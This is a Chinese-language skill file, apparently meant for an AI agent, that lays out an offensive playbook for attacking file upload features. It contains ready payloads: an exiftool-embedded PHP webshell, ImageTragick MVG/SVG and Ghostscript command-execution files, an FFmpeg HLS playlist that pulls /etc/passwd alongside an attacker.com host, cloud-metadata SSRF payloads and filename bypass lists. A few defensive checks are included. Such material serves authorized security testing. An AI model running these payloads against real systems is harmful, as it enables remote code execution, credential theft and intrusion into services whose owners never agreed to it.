---
name: upload-insecure-files
description: >-
  不安全文件上传——测试上传校验、存储路径、处理管线、预览行为、覆盖风险与上传到 RCE 链路时用。
category: web
layer: technique
tags: [technique, web, upload, files]
---

# 技能：不安全文件上传——验证绕过、存储滥用与处理链

> **AI 加载指令**：专家文件上传攻击剧本。目标接受文件/导入/头像/媒体/文档/压缩包且需完整工作流时使用：验证绕过、存储路径滥用、上传后访问、解析器利用、多租户覆盖，串链为 XSS、XXE、CMDi、遍历或业务逻辑影响。Web 服务器解析、PUT 利用及特定 CVE（WebLogic、Flink、Tomcat）见 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

[SCENARIOS.md](./SCENARIOS.md)：IIS 解析（`x.asp/` 目录、`;` 分号 `shell.asp;.jpg`）；Nginx `avatar.jpg/.php` + `cgi.fix_pathinfo=1`；Apache 多扩展名/`AddHandler`/CVE-2017-15715 `\n`；PUT 利用——IIS WebDAV PUT+COPY、Tomcat CVE-2017-12615 `readonly`+`.jsp/`；WebLogic CVE-2018-2894 经 Web Service Test Page 任意上传；Apache Flink CVE-2020-17518 路径遍历上传；上传+解析链——EXIF PHP + Nginx `/.php` path info；完整扩展名绕过表。

- [path traversal lfi](../path-traversal-lfi/SKILL.md)——文件名/解压路径/包含路径变为文件系统控制时
- [xss cross site scripting](../xss-cross-site-scripting/SKILL.md)——上传内容在浏览器上下文渲染时
- [xxe xml external entity](../xxe-xml-external-entity/SKILL.md)——接受 SVG、OOXML 或 XML 导入时
- [cmdi command injection](../cmdi-command-injection/SKILL.md)——处理器/转换器/媒体流水线执行系统工具时
- [business logic vulnerabilities](../business-logic-vulnerabilities/SKILL.md)——配额/覆盖/审批/存储路径产生逻辑缺陷时
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md)——Tomcat + WAF 在 `filename*` 拦截 `.jsp` 时：`RFC2231Utility` 将每字符收窄为字节，`1.陪sp`（U+966A 低字节=`j`）写入为 `1.jsp`，WAF 看不到 `.jsp`

## 1. 核心模型与侦察

四项信任边界：1. **接收**（存储前验证）；2. **存储**（写到哪、文件名/权限）；3. **处理**（后台工具/转换器/扫描器/解析器/解压程序接触）；4. **提供**（下载/渲染/转换/共享）。漏洞常出现在与上传验证不同的另一阶段。

侦察：哪些扩展名被允许/拒绝/规范化？后端信任扩展名、MIME、magic bytes 还是全部？文件是否被重命名/转码/解压/扫描/重新托管？检索是直接提供、经代理、带签名还是 CDN？用户能否预测/覆盖另一用户路径？文件名/元数据/预览是否回显到 HTML、日志或 PDF？

## 2. 验证绕过矩阵

| 验证方式 | 测试内容 |
|---|---|
| 扩展名黑名单 | 双扩展名、大小写切换、尾随点、替代分隔符 |
| 仅 content-type | 不匹配的 multipart `Content-Type`、浏览器与代理重写差异 |
| 仅 magic-byte | 多格式文件（polyglot），或合法头部加危险尾部 |
| 服务端重命名 | 危险内容在重命名及后续渲染后是否仍存在 |
| 仅限图片策略 | SVG、畸形图片加元数据、解析器差异 |
| 仅前端 JS | 禁用 JS / 重放原始 multipart 请求 |
| `getimagesize` 头部检查 | 危险尾部前加合法图片头部 |
| `.user.ini` / `.htaccess` | PHP-FPM/Apache 按目录执行的配置 |
| 仅压缩包或导入 | zip 内容、嵌套路径名、XML 成员、解压行为 |

代表样本：`shell.php.jpg`、`avatar.jpg.php`、`file.asp;.jpg`、`file.php%00.jpg`、`file.svg`、`archive.zip`。仅上传成功而无危险检索或处理不够。

## 3. 存储与检索滥用

路径模式：`/uploads/USER_ID/avatar.png`、`/files/org-slug/report.pdf`、`/cdn/tmp/<uuid>/<filename>`。测试：猜测 ID/slug/UUID 跨租户读取；复用另一用户文件名覆盖；文件名/压缩包成员的路径规范化缺陷；私有文件经直接对象 URL 暴露。

文件名回显面（安全文件也变危险，视为存储型输入）：图库 HTML、管理审核面板、PDF/CSV 导出、日志/审计视图、邮件通知。

## 4. 处理链

| 处理器 | 风险 |
|---|---|
| 图片缩放/缩略图 | 解析器差异、ImageMagick/库缺陷、元数据回显 |
| 视频/音频转码 | FFmpeg 式解析与协议滥用 |
| 压缩包解压 | zip slip、覆盖、解压炸弹 |
| 文档导入 | CSV 公式注入、Office XML 解析、宏相关工作流 |
| XML/SVG 解析 | XXE、SSRF、本地文件泄露 |
| HTML 转 PDF/预览渲染 | SSRF、脚本执行、本地文件引用 |
| AV/DLP 扫描 | 解压深度、隐藏嵌套内容、竞态条件 |

需证明：① 文件被处理器接触；② 处理器行为与验证器不同；③ 差异产生实际影响（读取、执行、覆盖、SSRF 或存储型客户端执行）。

## 5. 高价值利用路径与串链

- **浏览器执行**：活动内容 SVG；内联渲染的 HTML/文本；回显到 HTML 的 EXIF/文件名。
- **XML 与文档**：SVG XXE（文件读取/SSRF）；OOXML 导入（XML 实体滥用）；CSV 导入（执行公式）。
- **服务端执行/文件系统**：调用 shell 的转换器；zip slip；上传转 LFI。
- **访问控制与共享**：私有上传经可预测 URL 访问；审核路径仍公开；替换另一用户资源。

串链映射：接受 SVG/XML → [xxe xml external entity](../xxe-xml-external-entity/SKILL.md)；文件名/元数据回显 → [xss cross site scripting](../xss-cross-site-scripting/SKILL.md)；转换器调用 shell → [cmdi command injection](../cmdi-command-injection/SKILL.md)；解压路径可控 → [path traversal lfi](../path-traversal-lfi/SKILL.md)；覆盖/配额/审批/租户缺陷 → [business logic vulnerabilities](../business-logic-vulnerabilities/SKILL.md)。

## 6. 授权与业务逻辑

配额在 UI 强制但 API 未强制；套餐限制在上传页检查但导入端点未检查；文件所有权在列表视图检查但直接下载/替换端点未检查；直接调用存储端点绕过审批；删除/替换缺对象级授权。路径含账户/项目/组织标识符时执行 A/B 授权测试。

## 7. 测试序列与检查清单

1. 上传无害标记文件，梳理重命名、路径和检索行为。
2. 尝试验证绕过样本和活动内容样本。
3. 检查检索是附件、内联渲染、转换后预览还是后台处理。
4. 若存在处理，按家族转向：XSS、XXE、CMDi、zip slip 或 SSRF。
5. 对文件 ID、替换端点和公开 URL 执行租户边界与覆盖测试。

```text
[] 分别确认接收/存储/处理/提供各阶段
[] 测试一种扩展名绕过和一种基于内容的 payload
[] 检查内联渲染与强制下载
[] 检查文件名、元数据和预览面回显
[] 探测处理链：图片、压缩包、XML、文档、PDF
[] 对读取、替换、删除和共享执行 A/B 授权
[] 梳理可预测路径与公开/私有 URL 边界
```

## 8. 成功率模型与编辑器路径

`P(RCE via Upload) = P(bypass_detection) × P(obtain_path) × P(execute_via_webserver)`。忽略**路径发现**（不知路径则绕过无用）与**服务端解析**（上传 `.php` 但服务器不解析则无 RCE）是常见失误

| 编辑器 | 常见上传路径 | 版本标识 |
|---|---|---|
| FCKeditor | `/fckeditor/editor/filemanager/connectors/` | `/fckeditor/_whatsnew.html` |
| CKEditor | `/ckeditor/` | `/ckeditor/CHANGES.md` |
| eWebEditor | `/ewebeditor/` | `/ewebeditor/admin_login.asp` |
| KindEditor | `/kindeditor/attached/` | `/kindeditor/kindeditor.js` |
| UEditor | `/ueditor/net/` 或 `/ueditor/php/` | `/ueditor/ueditor.config.js` |

验证缺陷分类（5 维）：**位置**（仅客户端、前后端不一致）；**方法**（不完整黑名单、仅 MIME/magic bytes）；**逻辑顺序**（检查后重命名、上传前验证）；**范围**（只查文件名不查内容、只查前几字节）；**执行上下文**（上传成功但由不同虚拟主机/handler 处理）。响应操纵：拦截响应→`allowedTypes` 加 `.php`→上传 `.php`。

IIS：`shell.asp;.jpg`→ASP 执行；`shell.asp::$DATA`→NTFS 数据流绕过扩展名检查。Apache：`shell.php.jpg`→`AddHandler php` 时执行；`shell.php\x0a`→换行绕过正则（CVE-2017-15715）。Nginx `cgi.fix_pathinfo=1`：`/uploads/image.jpg/anything.php`→PHP 将 image.jpg 当 PHP 处理。

## 9. 多格式文件

**GIFAR（GIF + JAR）**：`cat header.gif payload.jar > gifar.gif` —— GIF89a 头 + 填充 + JAR；浏览器看作 GIF，Java 看作 JAR → applet 执行（旧版），经 `<applet>` 加载。

**PNG + PHP**（PHP 注入 IDAT/tEXt，LFI 包含执行）：
```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.png
```
**JPEG + JS**（注释标记 0xFFFE，以 `Content-Type: text/html` 提供或 MIME 嗅探）：
```bash
exiftool -Comment='<script>alert(document.domain)</script>' photo.jpg
```
**PDF + JS**：
```text
%PDF-1.0
1 0 obj<</Pages 2 0 R>>endobj
2 0 obj<</Kids[3 0 R]/Count 1>>endobj
3 0 obj<</MediaBox[0 0 3 3]>>endobj
trailer<</Root 1 0 R>>
*/=alert('XSS')/*
```

## 10. ImageMagick 利用链

**CVE-2016-3714（ImageTragick）**：委托（外部程序）转换时特制文件触发 shell 命令执行。

MVG：
```text
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id > /tmp/pwned")'
pop graphic-context
```
SVG 委托：
```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg width="640px" height="480px"><image xlink:href="https://example.com/image.jpg&quot;|id > /tmp/pwned&quot;" x="0" y="0"/></svg>
```
Ghostscript（PDF/PS/EPS 委托，多次沙箱逃逸）：
```postscript
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id > /tmp/pwned) currentdevice putdeviceprops
```
以 `.eps`/`.ps`/`.pdf` 上传 → ImageMagick 调用 Ghostscript → RCE。
```text
□ ImageMagick 的 policy.xml 是否限制危险编码器？
  <policy domain="coder" rights="none" pattern="MVG" />
  <policy domain="coder" rights="none" pattern="MSL" />
  <policy domain="coder" rights="none" pattern="EPHEMERAL" />
  <policy domain="coder" rights="none" pattern="URL" />
  <policy domain="coder" rights="none" pattern="HTTPS" />
□ Ghostscript 是否已更新并做沙箱加固（-dSAFER）？
```

## 11. FFmpeg SSRF 与本地文件读取

HLS 文件读取（`.m3u8`/`.ts` 上传 → FFmpeg 处理 → 内容拼接发往攻击者）：
```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:http://attacker.com/header.txt|file:///etc/passwd
#EXT-X-ENDLIST
```
HLS SSRF（云元数据）：
```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
```
concat 本地文件包含：
```m3u8
#EXTM3U
#EXTINF:1,
concat:file:///etc/passwd|subfile,,start,0,end,0,,:
#EXT-X-ENDLIST
```
AVI + 字幕 SSRF：`ffmpeg -i input.avi -vf "subtitles=http://169.254.169.254/latest/meta-data/" output.avi`

## 12. 云存储

**S3 预签名 URL**：`PUT https://bucket.s3.amazonaws.com/uploads/avatar.jpg?X-Amz-Algorithm=AWS4-HMAC-SHA256&...&X-Amz-SignedHeaders=host;content-type`。content-type 不在 SignedHeaders：改 `Content-Type: image/jpeg`→`text/html` 上传 XSS，签名仍有效；路径只签前缀：key `uploads/avatar.jpg`→`uploads/../admin/config.json`。
```text
□ SignedHeaders 中包含哪些头？（必须含 content-type）
□ 签名的是完整 key 路径还是仅前缀？
□ 上传桶与提供服务的桶是否相同？（写入 CDN 服务的桶 → 存储型 XSS）
□ ACL 是否被签名？（防止对敏感上传设置 public-read）
```
**Azure SAS**：容器级写 SAS→可写任意 blob；服务级 SAS→可能列举/读取其它 blob；检查 `sr=`、`sp=`、`se=`。**GCS 签名 URL**：检查签名是否含 Content-Type；可恢复上传 URL 权限可能更宽；V4 验证 `X-Goog-SignedHeaders` 含 content-type。

## 13. Content-Type 验证绕过

双扩展名：`shell.php.jpg`（Apache AddHandler 执行）、`shell.asp;.jpg`（IIS 分号）、`shell.php%00.jpg`（空字节，PHP < 5.3.4/旧 Java）、`shell.php.xxxxx`（未知扩展名→Apache 回退前一 handler）。

MIME 嗅探（缺 `X-Content-Type-Options: nosniff` 或未发 `Content-Type`）：上传 HTML/JS 内容但图片扩展名 → 浏览器嗅探为 HTML 执行 → 存储型 XSS。
```text
Content-Disposition: form-data; name="file"; filename="avatar.jpg"
Content-Type: image/jpeg
# 文件内容：<?php system($_GET['cmd']); ?>
# 服务器信任 Content-Type（image/jpeg）→ 通过验证
# 但以 .php 扩展名存储 → 作为 PHP 执行
```
大小写：`shell.PhP` `shell.pHP` `shell.Php` `shell.aSp` `shell.jSp` `shell.ASPX`。
尾随字符：`shell.php.`（Windows 剥离点）、`shell.php::$DATA`（NTFS 数据流/IIS）、`shell.php\x20`（尾随空格）、`shell.php%20`（URL 编码空格）。
